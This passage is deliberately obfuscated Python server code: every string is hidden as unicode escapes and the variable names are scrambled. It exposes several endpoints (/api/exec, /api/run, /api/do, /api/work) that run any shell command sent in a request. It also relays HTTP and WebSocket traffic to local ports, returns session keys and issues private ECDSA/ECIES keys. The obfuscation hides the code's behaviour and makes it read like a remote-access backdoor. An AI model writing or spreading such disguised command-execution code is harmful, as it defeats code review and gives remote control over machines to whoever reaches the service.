        O0_var_1898, O0_var_1899, O0_var_1900 = await O0_fn_52(O0_var_1897, port=O0_var_1892, whitelist=O0_fn_66(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')), method=request.method, path=codecs.decode('\\u002f', 'unicode_escape') + rest, query=request.scope.get(codecs.decode('\\u0071\\u0075\\u0065\\u0072\\u0079\\u005f\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), b'').decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape')), headers=O0_var_1894, body=O0_var_1893, relay_timeout=max(5.0, float(Config.KISAMA_HUB_RELAY_TIMEOUT)), max_body=max(1, int(Config.KISAMA_HUB_MAX_BODY)), forwarded_for=O0_var_1896)
    except LoopbackRelayError as exc:
        return _proxy_error_response(exc)
    O0_var_1901 = {O0_var_1902: O0_var_1903 for O0_var_1902, O0_var_1903 in O0_var_1899.items() if str(O0_var_1902).lower() not in _HUB_HOP_HEADERS and str(O0_var_1902).lower() != codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')}

    async def _relay_iter():
        try:
            async for O0_var_1904 in O0_var_1900.content.iter_any():
                yield O0_var_1904
        finally:
            O0_var_1900.release()
    return StreamingResponse(_relay_iter(), status_code=O0_var_1898, headers=O0_var_1901)

def _proxy_ws_dial_headers(O0_var_1905):
    O0_var_1906 = {}
    for O0_var_1907, O0_var_1908 in O0_var_1905 or []:
        O0_var_1909 = O0_var_1907.decode(codecs.decode('\\u006c\\u0061\\u0074\\u0069\\u006e\\u002d\\u0031', 'unicode_escape')).lower() if isinstance(O0_var_1907, bytes) else str(O0_var_1907).lower()
        if O0_var_1909 in _HUB_HOP_HEADERS or O0_var_1909.startswith(codecs.decode('\\u0073\\u0065\\u0063\\u002d\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074\\u002d', 'unicode_escape')) or O0_var_1909.startswith(codecs.decode('\\u0078\\u002d\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0068\\u0075\\u0062\\u002d', 'unicode_escape')):
            continue
        if O0_var_1909 in _PROXY_STRIPPED_AUTH_HEADERS:
            continue
        O0_var_1910 = O0_var_1908.decode(codecs.decode('\\u006c\\u0061\\u0074\\u0069\\u006e\\u002d\\u0031', 'unicode_escape')) if isinstance(O0_var_1908, bytes) else str(O0_var_1908)
        O0_var_1906[O0_var_1907.decode(codecs.decode('\\u006c\\u0061\\u0074\\u0069\\u006e\\u002d\\u0031', 'unicode_escape')) if isinstance(O0_var_1907, bytes) else str(O0_var_1907)] = O0_var_1910
    return O0_var_1906

async def _proxy_ws_pump_client_to_upstream(O0_var_1911, O0_var_1912):
    while True:
        O0_var_1913 = await O0_var_1911.receive()
        if O0_var_1913.get(codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')) == codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074\\u002e\\u0064\\u0069\\u0073\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074', 'unicode_escape'):
            return
        if O0_var_1913.get(codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')) == codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074\\u002e\\u0072\\u0065\\u0063\\u0065\\u0069\\u0076\\u0065', 'unicode_escape'):
            if O0_var_1913.get(codecs.decode('\\u0074\\u0065\\u0078\\u0074', 'unicode_escape')) is not None:
                await O0_var_1912.send_str(O0_var_1913[codecs.decode('\\u0074\\u0065\\u0078\\u0074', 'unicode_escape')])
            else:
                await O0_var_1912.send_bytes(O0_var_1913.get(codecs.decode('\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')) or b'')

async def _proxy_ws_pump_upstream_to_client(O0_var_1914, O0_var_1915):
    async for O0_var_1916 in O0_var_1914:
        if O0_var_1916.type == aiohttp.WSMsgType.BINARY:
            await O0_var_1915.send_bytes(O0_var_1916.data)
        elif O0_var_1916.type == aiohttp.WSMsgType.TEXT:
            await O0_var_1915.send_text(O0_var_1916.data)
        elif O0_var_1916.type in (aiohttp.WSMsgType.CLOSE, aiohttp.WSMsgType.CLOSING, aiohttp.WSMsgType.CLOSED, aiohttp.WSMsgType.ERROR):
            return

@app.websocket(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u0077\\u0073\\u002f\\u007b\\u0070\\u006f\\u0072\\u0074\\u007d\\u002f\\u007b\\u0072\\u0065\\u0073\\u0074\\u003a\\u0070\\u0061\\u0074\\u0068\\u007d', 'unicode_escape'))
@app.websocket(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u0077\\u0073\\u002f\\u007b\\u0070\\u006f\\u0072\\u0074\\u007d', 'unicode_escape'))
async def O0_fn_74(websocket: WebSocket, port: str, rest: str=codecs.decode('', 'unicode_escape')):
    try:
        O0_var_1917 = int(port)
        if not 1 <= O0_var_1917 <= 65535:
            raise ValueError(port)
    except ValueError:
        await websocket.accept()
        await websocket.close(code=1008, reason=codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u0070\\u006f\\u0072\\u0074\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % port[:80])
        return
    if O0_var_1917 not in O0_fn_66(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')):
        await websocket.accept()
        await websocket.close(code=1008, reason=codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u005f\\u006e\\u006f\\u0074\\u005f\\u0061\\u006c\\u006c\\u006f\\u0077\\u0065\\u0064\\u003a\\u0020\\u7aef\\u53e3\\u0020\\u0025\\u0064\\u0020\\u672a\\u5728\\u672c\\u5730\\u53cd\\u4ee3\\u767d\\u540d\\u5355', 'unicode_escape') % O0_var_1917)
        return
    O0_var_1918 = websocket.scope.get(codecs.decode('\\u0071\\u0075\\u0065\\u0072\\u0079\\u005f\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), b'').decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape'))
    O0_var_1919 = _proxy_ws_dial_headers(websocket.scope.get(codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape')))
    O0_var_1920 = codecs.decode('\\u0077\\u0073\\u003a\\u002f\\u002f\\u0031\\u0032\\u0037\\u002e\\u0030\\u002e\\u0030\\u002e\\u0031\\u003a\\u0025\\u0064\\u002f\\u0025\\u0073', 'unicode_escape') % (O0_var_1917, rest)
    if O0_var_1918:
        O0_var_1920 += codecs.decode('\\u003f', 'unicode_escape') + O0_var_1918
    O0_var_1921 = getattr(websocket.app.state, codecs.decode('\\u006c\\u006f\\u006f\\u0070\\u0062\\u0061\\u0063\\u006b\\u005f\\u0073\\u0065\\u0073\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'), None)
    if O0_var_1921 is None or O0_var_1921.closed:
        O0_var_1921 = aiohttp.ClientSession(auto_decompress=False)
        websocket.app.state.loopback_session = O0_var_1921
    await websocket.accept()
    try:
        async with O0_var_1921.ws_connect(O0_var_1920, headers=O0_var_1919, autoping=True, timeout=None) as O0_var_1922:
            O0_var_1923 = asyncio.create_task(_proxy_ws_pump_client_to_upstream(websocket, O0_var_1922))
            O0_var_1924 = asyncio.create_task(_proxy_ws_pump_upstream_to_client(O0_var_1922, websocket))
            await asyncio.wait({O0_var_1923, O0_var_1924}, return_when=asyncio.FIRST_COMPLETED)
            for O0_var_1925 in (O0_var_1923, O0_var_1924):
                O0_var_1925.cancel()
    except Exception:
        pass
    finally:
        try:
            await websocket.close()
        except Exception:
            pass

@app.websocket(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u007b\\u0070\\u006f\\u0072\\u0074\\u007d\\u002f\\u007b\\u0072\\u0065\\u0073\\u0074\\u003a\\u0070\\u0061\\u0074\\u0068\\u007d', 'unicode_escape'))
@app.websocket(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u007b\\u0070\\u006f\\u0072\\u0074\\u007d', 'unicode_escape'))
async def O0_fn_75(websocket: WebSocket, port: str, rest: str=codecs.decode('', 'unicode_escape')):
    await O0_fn_74(websocket, port, rest)

async def O0_fn_76(request: Request) -> ExecRequestJSON:
    O0_var_1926 = await request.body()
    O0_var_1927 = O0_var_1926.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')).strip()
    if not O0_var_1927:
        raise HTTPException(status_code=400, detail=codecs.decode('\\u0045\\u006d\\u0070\\u0074\\u0079\\u0020\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0020\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'))
    try:
        return ExecRequestJSON.model_validate_json(O0_var_1927)
    except Exception:
        return ExecRequestJSON(cmd=O0_var_1927)

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0062\\u0061\\u0073\\u0065\\u0069\\u006e\\u0066\\u006f', 'unicode_escape'), response_model=BaseInfoResponse)
async def O0_fn_77(request: Request):
    O0_var_1928 = await Config.get_baseinfo_p_snapshot()
    O0_var_1929 = await Config.get_baseinfo_local_snapshot(O0_var_1928.get(codecs.decode('\\u0076\\u0069\\u0072\\u0074\\u0075\\u0061\\u006c\\u0069\\u007a\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('', 'unicode_escape')))
    O0_var_1930 = await Config.get_baseinfo_net_snapshot()
    O0_var_1931 = SystemInfoCollector.assemble_base_info(O0_var_1928, O0_var_1929, O0_var_1930)
    if getattr(request.state, codecs.decode('\\u0069\\u0073\\u005f\\u0061\\u0075\\u0074\\u0068\\u0065\\u006e\\u0074\\u0069\\u0063\\u0061\\u0074\\u0065\\u0064', 'unicode_escape'), False):
        O0_var_1931[codecs.decode('\\u0073\\u0065\\u0073\\u0073\\u0069\\u006f\\u006e\\u005f\\u006b\\u0065\\u0079', 'unicode_escape')] = Config.SESSION_KEY
        O0_var_1931[codecs.decode('\\u006e\\u006f\\u0069\\u0073\\u0065\\u005f\\u006b\\u0065\\u0079', 'unicode_escape')] = Config.NOISE_KEY
    else:
        O0_var_1931[codecs.decode('\\u0073\\u0065\\u0073\\u0073\\u0069\\u006f\\u006e\\u005f\\u006b\\u0065\\u0079', 'unicode_escape')] = None
        O0_var_1931[codecs.decode('\\u006e\\u006f\\u0069\\u0073\\u0065\\u005f\\u006b\\u0065\\u0079', 'unicode_escape')] = None
    if Config.KMODE == codecs.decode('\\u0031', 'unicode_escape'):
        KModeController.on_baseinfo_success()
    return O0_var_1931

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), response_model=StatusResponse)
async def O0_fn_78(request: Request):
    O0_var_1932 = time.time()
    if Config._status_lock is None:
        Config._status_lock = asyncio.Lock()
    async with Config._status_lock:
        if Config._status_cache is None or O0_var_1932 - Config._status_cache_time > Config.STATUS_CACHE_TTL:
            Config._status_cache = await SystemInfoCollector().get_realtime_info()
            Config._status_cache_time = O0_var_1932
            Logger.debug(codecs.decode('\\U0001f504\\u0020\\u005b\\u0043\\u0061\\u0063\\u0068\\u0065\\u005d\\u0020\\u0053\\u0074\\u0061\\u0074\\u0075\\u0073\\u0020\\u5b9e\\u65f6\\u76d1\\u63a7\\u7f13\\u5b58\\u5df2\\u8fc7\\u671f\\uff0c\\u5df2\\u91cd\\u65b0\\u751f\\u6210\\u5ea6\\u91cf\\u5feb\\u7167\\u3002', 'unicode_escape'))
        else:
            Logger.debug(codecs.decode('\\U0001f4e6\\u0020\\u005b\\u0043\\u0061\\u0063\\u0068\\u0065\\u005d\\u0020\\u0053\\u0074\\u0061\\u0074\\u0075\\u0073\\u0020\\u547d\\u4e2d\\u76d1\\u63a7\\u7f13\\u5b58\\u3002', 'unicode_escape'))
        O0_var_1933 = Config._status_cache.copy()
    return O0_var_1933

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0064\\u006f', 'unicode_escape'), response_model=ExecResponse)
@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0072\\u0075\\u006e', 'unicode_escape'), response_model=ExecResponse)
@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0077\\u006f\\u0072\\u006b', 'unicode_escape'), response_model=ExecResponse)
@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0065\\u0078\\u0065\\u0063', 'unicode_escape'), response_model=ExecResponse)
async def O0_fn_79(payload: ExecRequestJSON=Depends(O0_fn_76)):
    O0_var_1934 = payload.cmd
    O0_var_1935 = payload.cwd
    O0_var_1936 = payload.env
    O0_var_1937 = Config.Rtimeout
    O0_var_1938 = Config.EXEC_SHELL_MODE
    O0_var_1939 = {codecs.decode('\\u0073\\u0068\\u0065\\u006c\\u006c', 'unicode_escape'): O0_var_1938, codecs.decode('\\u0073\\u0074\\u0064\\u006f\\u0075\\u0074', 'unicode_escape'): subprocess.PIPE, codecs.decode('\\u0073\\u0074\\u0064\\u0065\\u0072\\u0072', 'unicode_escape'): subprocess.STDOUT, codecs.decode('\\u0073\\u0074\\u0064\\u0069\\u006e', 'unicode_escape'): subprocess.DEVNULL, codecs.decode('\\u0074\\u0069\\u006d\\u0065\\u006f\\u0075\\u0074', 'unicode_escape'): O0_var_1937, codecs.decode('\\u0074\\u0065\\u0078\\u0074', 'unicode_escape'): True, codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072\\u0073', 'unicode_escape'): codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape'), codecs.decode('\\u0063\\u0077\\u0064', 'unicode_escape'): O0_var_1935}
    if O0_var_1936:
        O0_var_1939[codecs.decode('\\u0065\\u006e\\u0076', 'unicode_escape')] = {**os.environ, **O0_var_1936}
    try:
        O0_var_1940 = await asyncio.to_thread(subprocess.run, O0_var_1934, **O0_var_1939)
        return {codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074', 'unicode_escape'): O0_var_1940.stdout, codecs.decode('\\u0065\\u0078\\u0069\\u0074\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): O0_var_1940.returncode, codecs.decode('\\u0074\\u0069\\u006d\\u0065\\u006f\\u0075\\u0074', 'unicode_escape'): False, codecs.decode('\\u0063\\u006d\\u0064', 'unicode_escape'): O0_var_1934}
    except subprocess.TimeoutExpired as e:
        return {codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074', 'unicode_escape'): codecs.decode('\\u005b\\u0054\\u0049\\u004d\\u0045\\u004f\\u0055\\u0054\\u005d\\u000a', 'unicode_escape') + str(e.output or ''), codecs.decode('\\u0065\\u0078\\u0069\\u0074\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): 124, codecs.decode('\\u0074\\u0069\\u006d\\u0065\\u006f\\u0075\\u0074', 'unicode_escape'): True, codecs.decode('\\u0063\\u006d\\u0064', 'unicode_escape'): O0_var_1934}
    except Exception as e:
        return {codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074', 'unicode_escape'): codecs.decode('\\u005b\\u0045\\u0052\\u0052\\u004f\\u0052\\u005d\\u0020', 'unicode_escape') + str(str(e)), codecs.decode('\\u0065\\u0078\\u0069\\u0074\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): -1, codecs.decode('\\u0074\\u0069\\u006d\\u0065\\u006f\\u0075\\u0074', 'unicode_escape'): False, codecs.decode('\\u0063\\u006d\\u0064', 'unicode_escape'): O0_var_1934}

def _resolve_tempkey_format(O0_var_1941: str) -> str:
    O0_var_1942 = (O0_var_1941 or codecs.decode('', 'unicode_escape')).strip().lower()
    if O0_var_1942 in (codecs.decode('', 'unicode_escape'), codecs.decode('\\u0066\\u0075\\u006c\\u006c', 'unicode_escape')):
        return codecs.decode('\\u0066\\u0075\\u006c\\u006c', 'unicode_escape')
    if O0_var_1942 == codecs.decode('\\u0073\\u0068\\u006f\\u0072\\u0074', 'unicode_escape'):
        return codecs.decode('\\u0073\\u0068\\u006f\\u0072\\u0074', 'unicode_escape')
    raise HTTPException(status_code=422, detail=codecs.decode('\\u0066\\u006f\\u0072\\u006d\\u0061\\u0074\\u0020\\u006d\\u0075\\u0073\\u0074\\u0020\\u0062\\u0065\\u0020\\u0027\\u0066\\u0075\\u006c\\u006c\\u0027\\u0020\\u006f\\u0072\\u0020\\u0027\\u0073\\u0068\\u006f\\u0072\\u0074\\u0027', 'unicode_escape'))

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0065\\u006d\\u0070\\u006b\\u0065\\u0079', 'unicode_escape'), response_model=TempKeyResponse)
async def O0_fn_80(request: Request, ttl: int=Query(Config.TEMPKEY_DEFAULT_TTL_HOURS, ge=1, le=Config.TEMPKEY_MAX_TTL_HOURS), format: str=Query(codecs.decode('', 'unicode_escape'), description=codecs.decode('\\u54cd\\u5e94\\u5bc6\\u94a5\\u7f16\\u7801\\u003a\\u0020\\u7f3a\\u7701\\u002f\\u0066\\u0075\\u006c\\u006c\\u003d\\u0050\\u0045\\u004d\\u002b\\u0068\\u0065\\u0078\\u0020\\u5168\\u683c\\u5f0f\\u002c\\u0020\\u0073\\u0068\\u006f\\u0072\\u0074\\u003d\\u77ed\\u683c\\u5f0f\\u0020\\u0028\\u0030\\u002e\\u0035\\u002e\\u0038\\u0029', 'unicode_escape'))):
    O0_var_1943 = _resolve_tempkey_format(format)
    O0_var_1944 = request.app.state.temp_key_manager
    O0_var_1945 = O0_var_1944.get_or_create(ttl)
    if O0_var_1943 == codecs.decode('\\u0073\\u0068\\u006f\\u0072\\u0074', 'unicode_escape'):
        O0_var_1946 = TempKeyEcdsaPair(private_key=O0_var_1945[codecs.decode('\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065\\u005f\\u0068\\u0065\\u0078', 'unicode_escape')], public_key=O0_var_1945[codecs.decode('\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u0062\\u0036\\u0034', 'unicode_escape')])
        O0_var_1947 = TempKeyEciesPair(private_key=O0_var_1945[codecs.decode('\\u0065\\u0063\\u0069\\u0065\\u0073\\u005f\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065\\u005f\\u006b\\u0065\\u0079', 'unicode_escape')], public_key=O0_var_1945[codecs.decode('\\u0065\\u0063\\u0069\\u0065\\u0073\\u005f\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u0062\\u0036\\u0034', 'unicode_escape')])
    else:
        O0_var_1946 = TempKeyEcdsaPair(private_key=O0_var_1945[codecs.decode('\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065\\u005f\\u006b\\u0065\\u0079', 'unicode_escape')].strip(), public_key=O0_var_1945[codecs.decode('\\u0065\\u0063\\u0064\\u0073\\u0061\\u005f\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u006b\\u0065\\u0079', 'unicode_escape')].strip())
        O0_var_1947 = TempKeyEciesPair(private_key=O0_var_1945[codecs.decode('\\u0065\\u0063\\u0069\\u0065\\u0073\\u005f\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065\\u005f\\u006b\\u0065\\u0079', 'unicode_escape')], public_key=O0_var_1945[codecs.decode('\\u0065\\u0063\\u0069\\u0065\\u0073\\u005f\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u006b\\u0065\\u0079', 'unicode_escape')])
    O0_var_1948 = datetime.utcfromtimestamp(O0_var_1945[codecs.decode('\\u0065\\u0078\\u0070\\u0069\\u0072\\u0065\\u0073\\u005f\\u0061\\u0074', 'unicode_escape')]).isoformat() + codecs.decode('\\u005a', 'unicode_escape')
    return TempKeyResponse(status=codecs.decode('\\u006f\\u006b', 'unicode_escape'), key_id=O0_var_1945[codecs.decode('\\u006b\\u0065\\u0079\\u005f\\u0069\\u0064', 'unicode_escape')], ttl_seconds=O0_var_1945[codecs.decode('\\u0074\\u0074\\u006c\\u005f\\u0073\\u0065\\u0063\\u006f\\u006e\\u0064\\u0073', 'unicode_escape')], created_at=datetime.utcfromtimestamp(O0_var_1945[codecs.decode('\\u0063\\u0072\\u0065\\u0061\\u0074\\u0065\\u0064\\u005f\\u0061\\u0074', 'unicode_escape')]).isoformat() + codecs.decode('\\u005a', 'unicode_escape'), expires_at=O0_var_1948, ecdsa=O0_var_1946, ecies=O0_var_1947, mcp_token=O0_var_1945[codecs.decode('\\u006d\\u0063\\u0070\\u005f\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape')], mcp_expires_at=O0_var_1948)

class TaskStore:
    MAGIC = codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape')
    VERSION = 1
    OFF_VALUES = (codecs.decode('\\u006f\\u0066\\u0066', 'unicode_escape'), codecs.decode('\\u0030', 'unicode_escape'), codecs.decode('\\u006e\\u006f\\u006e\\u0065', 'unicode_escape'), codecs.decode('\\u0066\\u0061\\u006c\\u0073\\u0065', 'unicode_escape'))

    def __init__(self):
        self.enabled = False
        self.locked = False
        self.path = None
        self.key = None
        self.last_saved_at = None
        self.hubregs = []
        self.proxyports = {}
        self.argobinds = []
        self._lock = threading.Lock()
        self._resolve_config()

    @staticmethod
    def _home_dir():
        for O0_var_1949 in (os.environ.get(codecs.decode('\\u0055\\u0053\\u0045\\u0052\\u0050\\u0052\\u004f\\u0046\\u0049\\u004c\\u0045', 'unicode_escape')), os.environ.get(codecs.decode('\\u0048\\u004f\\u004d\\u0045', 'unicode_escape')), os.path.expanduser(codecs.decode('\\u007e', 'unicode_escape'))):
            if O0_var_1949 and os.path.isdir(O0_var_1949):
                return O0_var_1949
        return os.getcwd()

    def _resolve_config(self):
        O0_var_1950 = os.getenv(codecs.decode('\\u004b\\u0053\\u0054\\u004f\\u0052\\u0045', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()
        if O0_var_1950.lower() in self.OFF_VALUES:
            Logger.info(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\U0001f4be\\u0020\\u004b\\u0053\\u0054\\u004f\\u0052\\u0045\\u003d\\u006f\\u0066\\u0066\\u002c\\u0020\\u4efb\\u52a1\\u6301\\u4e45\\u5316\\u5df2\\u663e\\u5f0f\\u5173\\u95ed', 'unicode_escape'))
            return
        O0_var_1951 = os.getenv(codecs.decode('\\u004b\\u0053\\u0054\\u004f\\u0052\\u0045\\u005f\\u004b\\u0045\\u0059', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()
        if not O0_var_1950:
            O0_var_1950 = os.path.join(self._home_dir(), codecs.decode('\\u002e\\u0074\\u006d\\u0070', 'unicode_escape'), codecs.decode('\\u0073\\u0074\\u006f\\u0072\\u0065\\u002e\\u0065\\u006e\\u0063', 'unicode_escape'))
        O0_var_1952 = self._parse_key(O0_var_1951)
        if O0_var_1952 is None:
            if O0_var_1951:
                Logger.error(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\u274c\\u0020\\u004b\\u0053\\u0054\\u004f\\u0052\\u0045\\u005f\\u004b\\u0045\\u0059\\u0020\\u975e\\u6cd5\\u0020\\u0028\\u9700\\u0020\\u0062\\u0061\\u0073\\u0065\\u0036\\u0034\\u002f\\u0068\\u0065\\u0078\\u0020\\u7f16\\u7801\\u7684\\u0020\\u0033\\u0032\\u0020\\u5b57\\u8282\\u0029\\u002c\\u0020\\u4efb\\u52a1\\u6301\\u4e45\\u5316\\u4fdd\\u6301\\u5173\\u95ed', 'unicode_escape'))
            else:
                Logger.info(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\U0001f4be\\u0020\\u004b\\u0053\\u0054\\u004f\\u0052\\u0045\\u005f\\u004b\\u0045\\u0059\\u0020\\u672a\\u8bbe\\u7f6e\\u002c\\u0020\\u4efb\\u52a1\\u6301\\u4e45\\u5316\\u672a\\u542f\\u7528', 'unicode_escape'))
            return
        self.path = O0_var_1950
        self.key = O0_var_1952
        self.enabled = True
        Logger.info(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\U0001f4be\\u0020\\u4efb\\u52a1\\u6301\\u4e45\\u5316\\u5df2\\u542f\\u7528\\u003a\\u0020', 'unicode_escape') + str(self.path))

    @staticmethod
    def _parse_key(raw: str) -> Optional[bytes]:
        if not raw:
            return None
        import re
        try:
            if re.fullmatch(codecs.decode('\\u005b\\u0030\\u002d\\u0039\\u0061\\u002d\\u0066\\u0041\\u002d\\u0046\\u005d\\u007b\\u0036\\u0034\\u007d', 'unicode_escape'), raw):
                O0_var_1953 = bytes.fromhex(raw)
                return O0_var_1953 if len(O0_var_1953) == 32 else None
            O0_var_1954 = raw + codecs.decode('\\u003d', 'unicode_escape') * (-len(raw) % 4)
            O0_var_1953 = base64.b64decode(O0_var_1954, validate=True)
            return O0_var_1953 if len(O0_var_1953) == 32 else None
        except Exception:
            return None

    @classmethod
    def is_env_enabled(cls) -> bool:
        O0_var_1955 = os.getenv(codecs.decode('\\u004b\\u0053\\u0054\\u004f\\u0052\\u0045', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()
        if O0_var_1955.lower() in cls.OFF_VALUES:
            return False
        return cls._parse_key(os.getenv(codecs.decode('\\u004b\\u0053\\u0054\\u004f\\u0052\\u0045\\u005f\\u004b\\u0045\\u0059', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()) is not None

    def _load_doc(self):
        if not self.enabled:
            return None
        with self._lock:
            try:
                if not os.path.isfile(self.path):
                    return None
                with open(self.path, codecs.decode('\\u0072', 'unicode_escape'), encoding=codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')) as O0_var_1956:
                    O0_var_1957 = O0_var_1956.read().strip()
                if not O0_var_1957:
                    return None
                O0_var_1958 = CryptoManager.decrypt_data(O0_var_1957, self.key)
                if O0_var_1958 is None:
                    raise ValueError(codecs.decode('\\u89e3\\u5bc6\\u5931\\u8d25\\u0020\\u0028\\u5bc6\\u94a5\\u9519\\u8bef\\u6216\\u6570\\u636e\\u88ab\\u7be1\\u6539\\u0029', 'unicode_escape'))
                O0_var_1959 = json.loads(O0_var_1958)
                if not isinstance(O0_var_1959, dict) or O0_var_1959.get(codecs.decode('\\u006d\\u0061\\u0067\\u0069\\u0063', 'unicode_escape')) != self.MAGIC:
                    raise ValueError(codecs.decode('\\u006d\\u0061\\u0067\\u0069\\u0063\\u0020\\u4e0d\\u5339\\u914d', 'unicode_escape'))
                O0_var_1960 = int(O0_var_1959.get(codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'), 0))
                if O0_var_1960 > self.VERSION:
                    self.locked = True
                    Logger.error(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\u274c\\u0020\\u5b58\\u50a8\\u7248\\u672c\\u0020', 'unicode_escape') + str(O0_var_1960) + codecs.decode('\\u0020\\u9ad8\\u4e8e\\u652f\\u6301\\u7248\\u672c\\u0020', 'unicode_escape') + str(self.VERSION) + codecs.decode('\\u002c\\u0020\\u4fdd\\u7559\\u539f\\u6587\\u4ef6\\u4e0d\\u8986\\u76d6\\u002c\\u0020\\u672c\\u6b21\\u4ee5\\u7a7a\\u4efb\\u52a1\\u542f\\u52a8\\u4e14\\u6301\\u4e45\\u5316\\u53ea\\u8bfb', 'unicode_escape'))
                    return None
                if O0_var_1960 != self.VERSION:
                    raise ValueError(codecs.decode('\\u4e0d\\u652f\\u6301\\u7684\\u7248\\u672c\\u0020', 'unicode_escape') + str(O0_var_1960))
                return O0_var_1959
            except Exception as exc:
                self._quarantine(codecs.decode('\\u52a0\\u8f7d\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(exc))
                return None

    def load(self):
        self.hubregs = []
        self.proxyports = {}
        self.argobinds = []
        O0_var_1961 = self._load_doc()
        if O0_var_1961 is None:
            return ([], {})
        O0_var_1962 = O0_var_1961.get(codecs.decode('\\u0064\\u0061\\u0074\\u0061', 'unicode_escape')) or {}
        O0_var_1963 = [str(O0_var_1964) for O0_var_1964 in O0_var_1962.get(codecs.decode('\\u006f\\u006e\\u0065\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape')) or []]
